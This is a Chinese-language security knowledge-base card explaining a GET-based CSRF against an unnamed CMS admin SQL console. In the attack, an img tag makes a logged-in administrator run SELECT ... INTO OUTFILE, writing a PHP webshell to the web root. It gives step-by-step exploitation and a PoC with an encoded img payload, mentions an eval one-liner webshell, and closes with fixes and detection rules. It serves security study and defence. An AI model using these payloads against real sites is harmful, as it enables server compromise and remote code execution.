---
id: web-generic-csrf-cms-admin-sql-console-method-agnostic-get-outfile-webshell
title: 某 CMS 后台在线 SQL 执行接口不限定请求方法（未初始化变量接收参数）：POST 改 GET 后用 img 标签 CSRF 诱导管理员执行 INTO OUTFILE 写 WebShell
type: scenario
domain: web
path: web/generic/csrf
technique: csrf-method-agnostic-sql-console-get-into-outfile-webshell
tags:
- php
- csrf
- get
- sql-execution
- into-outfile
- webshell
- cms
- admin
- img-tag
- method-agnostic
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1529
  verified_at: '2026-12-22T11:55:11+08:00'
  notes: 已对照原文核对：未初始化变量接收参数使 POST 接口可改 GET、img 标签 CSRF 投递、INTO OUTFILE 写马等机制与原文一致；原文未公开产品名，卡内保持匿名；原文外链图未下载，正文文字与代码片段可支撑结论。dedup 为 new，与 phpMyAdmin CSRF 卡非同一条利用链。
url: /docs/web/generic/csrf/web-generic-csrf-cms-admin-sql-console-method-agnostic-get-outfile-webshell/
draft: false
kb_aliases:
- GET 型 CSRF getshell
- CSRF 执行 SQL 写马
- POST 改 GET CSRF
- 后台数据库管理 CSRF
- img 标签 CSRF SQL 执行
- 未初始化变量接收参数 GET CSRF
- 在线 SQL INTO OUTFILE 写 webshell
- 数据库管理功能 CSRF 写 webshell
---

## 一句话结论

某 CMS 后台「数据库管理」可在线执行 SQL，前端虽以 POST 提交，但后端用未初始化变量接收参数（`$sql=StripSlashes($sql)`，不校验请求方法），把请求改成 GET 依然生效；攻击者把 `select '<?php phpinfo();?>' into outfile 'C:/WWW/1.php';` 这类 SQL 整体 URL 编码后拼进该 GET 接口，放进 `<img src>` 诱导已登录管理员访问，即可借管理员会话把 PHP WebShell 写进网站根目录。

## 原理

- **CSRF 成立的基础**：浏览器向目标站发起的跨站请求会自动携带该站 Cookie；后台只凭会话识别管理员身份，请求里没有不可预测的附加参数，服务端就无法区分请求出自本人还是第三方页面。
- **为什么 POST 能变 GET**：该后台 SQL 执行功能的页面用 POST 提交，但后端 PHP 只写 `$sql=StripSlashes($sql)`——`$sql` 之前未定义，这种写法直接接收同名请求参数（register_globals 风格/`$_REQUEST` 语义），不区分 `$_GET`/`$_POST`。因此同一接口用 `?sql=...` 的 GET 请求访问效果相同；抓包时把 POST 改成 GET 重放即可验证。
- **为什么选 GET 投递**：GET 型 CSRF 不需要用户点击，`<img src="...">` 一加载就发请求；`img` 是无需 CORS 预检的简单请求，跨站页面可以投放，目标站内任意可插入 HTML 的位置（留言、评论、资料等）也能投放。
- **危害链**：在线 SQL 执行是后台合法功能，语句以数据库账号权限执行；MySQL 的 `SELECT ... INTO OUTFILE` 在数据库用户有 `FILE` 权限、`secure_file_priv` 允许且 Web 目录可写时能写出任意文件，写入 `<?php ... ?>` 即得 WebShell。整个过程不需要回读响应（盲 CSRF），通过访问落地文件确认成功。
- **路径**：原文用 `C:/WWW/1.php` 这类 Windows 绝对路径；绝对路径可从 phpinfo、报错信息、配置文件或备份中获取。

## 触发条件

- 后台存在在线 SQL 执行/数据库管理功能，且接口无 CSRF Token、不校验 Origin/Referer。
- 后端用未初始化变量或 `$_REQUEST` 方式接收参数，不限制 HTTP 请求方法（或接口本身就用 GET 执行 SQL）。
- 数据库账号具备 `FILE` 权限，`secure_file_priv` 为空或允许目标目录，Web 根目录可写，且已知绝对路径。
- 受害者（管理员）已登录后台、会话有效，并访问了攻击者投放的页面/HTML 注入点。
- 浏览器对跨站请求携带会话 Cookie 未做 SameSite 拦截（老浏览器，或会话 Cookie 未显式设置 SameSite）。

## 利用步骤

1. 登录后台，在数据库管理/在线 SQL 功能执行一条普通语句，抓包确认接口与参数（原文为 `/admin/index.php?lfj=mysql&action=sql&t=1`，POST 体含 `sql`）。
2. 把 POST 改为 GET，把参数拼进 query string 重放；若仍能执行 SQL，说明后端不校验请求方法，GET 型 CSRF 可行。
3. 确认 Web 根绝对路径，构造 SQL：`select '<?php phpinfo();?>' into outfile 'C:/WWW/1.php';`（可换成 `eval($_POST[...])` 一句话马）。
4. 把 SQL 整体 URL 编码，拼成 GET URL。
5. 投递：把 URL 放进 `<img src="...">`，构造页面或插入目标站任何可被管理员浏览的位置，诱导管理员访问。
6. 管理员浏览器带 Cookie 发起 GET → 服务端执行 SQL → 文件落到 Web 根；访问 `http://TARGET/1.php` 验证。

## PoC

```text
# 原始请求形态（后台数据库管理，POST）
POST /admin/index.php?lfj=mysql&action=sql&t=1 HTTP/1.1
...
sql=<SQL>

# 改 GET 重放（后端未初始化变量接收 $sql，不校验请求方法）
GET /admin/index.php?lfj=mysql&action=sql&t=1&sql=select%20%27%3C%3Fphp%20phpinfo%28%29%3B%3F%3E%27%20into%20outfile%20%27C%3A%2FWWW%2F1.php%27%3B

# img 标签投递（%XX 解码后即 select '<?php phpinfo();?>' into outfile 'C:/WWW/1.php';）
<img src="http://TARGET/admin/index.php?lfj=mysql&action=sql&t=1&sql=%73%65%6c%65%63%74%20%27%3c%3f%70%68%70%20%70%68%70%69%6e%66%6f%28%29%3b%3f%3e%27%20%69%6e%74%6f%20%6f%75%74%66%69%6c%65%20%27%43%3a%2f%57%57%57%2f%31%2e%70%68%70%27%3b">
```

## 变体与关联

- **POST 型兜底**：若接口只认 POST（GET 不生效），改用自动提交隐藏表单的 POST CSRF，见 [[web-generic-csrf-missing-token-state-changing-endpoint]]。
- **SQL 载荷变体**：`INTO OUTFILE` 写一句话马/eval 马、`INTO DUMPFILE` 写二进制、`LOAD_FILE()` 读文件、改管理员口令或插入管理员记录；写文件受 `FILE` 权限与 `secure_file_priv` 限制。
- **投递变体**：`<img>`、`<iframe>`、短链、302 跳转、目标站内存储型 XSS/HTML 注入点。
- **同 sink 关联**：[[web-generic-csrf-phpmyadmin-47x-sql-query-get-arbitrary-sql]]（phpMyAdmin `sql.php?sql_query=` 缺 Token 的 GET CSRF 任意 SQL）。同为「CSRF → 执行 SQL」，但该卡是特定产品 GET 接口缺 Token；本卡是后台 POST 功能因后端用未初始化变量接收参数、不校验请求方法而可改 GET 投递，入口与触发机制不同。
- **Token 绕过**：若接口有 Token，参见 [[web-generic-csrf-token-validation-request-method-get-bypass]]、[[web-generic-csrf-token-validation-presence-remove-parameter]] 等。
- **边界**：数据库账号无 `FILE` 权限或 `secure_file_priv` 限制目录时不能写文件（可退化为改密/改数据）；管理员未登录或会话失效无效；现代浏览器默认 SameSite=Lax 会让跨站子资源（img/iframe）不带 Cookie，但顶级 GET 导航仍会携带，可按浏览器策略调整投递方式。

## 检测与防御

- **修复**：所有后台执行类/状态变更接口（包括 SQL 执行）校验 CSRF Token，并校验 Origin/Referer；会话 Cookie 设置 `SameSite=Lax/Strict`、`Secure`。
- **收缩面**：后台数据库管理/SQL 执行功能不对公网开放或限制来源 IP；数据库账号最小权限、去掉 `FILE` 权限；MySQL 设置 `secure_file_priv` 指向不可写 Web 的目录；Web 根目录禁止数据库进程写。
- **检测**：SQL 执行接口出现 GET 请求、`sql` 参数含 `INTO OUTFILE`/`LOAD_FILE`；Referer 为外站或为空；同一会话无页面交互却执行 SQL；Web 目录出现新文件；数据库审计日志出现 `SELECT ... INTO OUTFILE`。
